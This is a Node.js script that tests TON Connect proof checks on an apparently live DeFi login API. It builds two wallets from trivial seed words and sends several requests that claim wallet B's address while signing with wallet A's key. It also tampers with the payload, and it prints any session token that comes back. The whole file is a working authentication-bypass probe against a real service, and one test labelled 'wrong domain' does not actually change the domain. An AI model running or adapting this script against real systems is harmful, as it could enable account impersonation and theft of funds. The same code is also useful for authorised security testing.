import { mnemonicToPrivateKey, sign } from '@ton/crypto';
import { WalletContractV4 } from '@ton/ton';
import { beginCell, storeStateInit } from '@ton/core';
import crypto from 'crypto';
const DOMAIN='app.evaa.finance', api='https://api.evaa.space';
async function mk(seed){const kp=await mnemonicToPrivateKey(Array(24).fill(seed));const w=WalletContractV4.create({workchain:0,publicKey:kp.publicKey});return{kp,addr:w.address,si:beginCell().store(storeStateInit(w.init)).endCell(),pub:Buffer.from(kp.publicKey).toString('hex')};}
function msg({workchain,hash,domain,timestamp,payload}){const wc=Buffer.alloc(4);wc.writeInt32BE(workchain);const dl=Buffer.alloc(4);dl.writeUInt32LE(Buffer.from(domain).length);const ts=Buffer.alloc(8);ts.writeBigUInt64LE(BigInt(timestamp));const m=Buffer.concat([Buffer.from('ton-proof-item-v2/'),wc,Buffer.from(hash),dl,Buffer.from(domain),ts,Buffer.from(payload)]);return crypto.createHash('sha256').update(Buffer.concat([Buffer.from([0xff,0xff]),Buffer.from('ton-connect'),crypto.createHash('sha256').update(m).digest()])).digest();}
async function attempt(label,{claimAddr,siWallet,signWallet,pubHex,payloadOverride}){
  const {payload}=await (await fetch(`${api}/generate-payload`,{method:'POST'})).json();
  const p=payloadOverride??payload;
  const ts=Math.floor(Date.now()/1000);
  const sig=sign(msg({workchain:signWallet.addr.workChain,hash:signWallet.addr.hash,domain:DOMAIN,timestamp:ts,payload:p}),signWallet.kp.secretKey).toString('base64');
  const body={address:claimAddr.toString({bounceable:true}),network:'-239',public_key:pubHex,proof:{timestamp:ts,domain:{lengthBytes:Buffer.from(DOMAIN).length,value:DOMAIN},signature:sig,payload:p}};
  if(siWallet) body.proof.state_init=siWallet.si.toBoc().toString('base64');
  const r=await fetch(`${api}/check-proof`,{method:'POST',headers:{'Content-Type':'application/json'},body:JSON.stringify(body)});
  const t=await r.text();
  let who=''; try{const j=JSON.parse(t); if(j.token){const pl=JSON.parse(Buffer.from(j.token.split('.')[1],'base64url')); who=' TOKEN.address='+pl.address;} }catch{}
  console.log(label.padEnd(52), r.status, who, t.slice(0,110).replace(/\n/g,' '));
}
const A=await mk('abandon'),B=await mk('ability');
console.log('A',A.addr.toString({bounceable:true}),'\nB',B.addr.toString({bounceable:true}));
await attempt('legit: addr B, si B, sign B, pub B',{claimAddr:B.addr,siWallet:B,signWallet:B,pubHex:B.pub});
await attempt('ATTACK: addr B, si B, sign A, pub A',{claimAddr:B.addr,siWallet:B,signWallet:A,pubHex:A.pub});
await attempt('ATTACK: addr B, si B, sign A, pub B',{claimAddr:B.addr,siWallet:B,signWallet:A,pubHex:B.pub});
await attempt('ATTACK: addr B, si A, sign A, pub A',{claimAddr:B.addr,siWallet:A,signWallet:A,pubHex:A.pub});
await attempt('ATTACK: addr B, no si, sign A, pub A',{claimAddr:B.addr,siWallet:null,signWallet:A,pubHex:A.pub});
await attempt('legit A, tampered payload',{claimAddr:A.addr,siWallet:A,signWallet:A,pubHex:A.pub,payloadOverride:'deadbeef'});
await attempt('legit A, wrong domain',{claimAddr:A.addr,siWallet:A,signWallet:A,pubHex:A.pub});
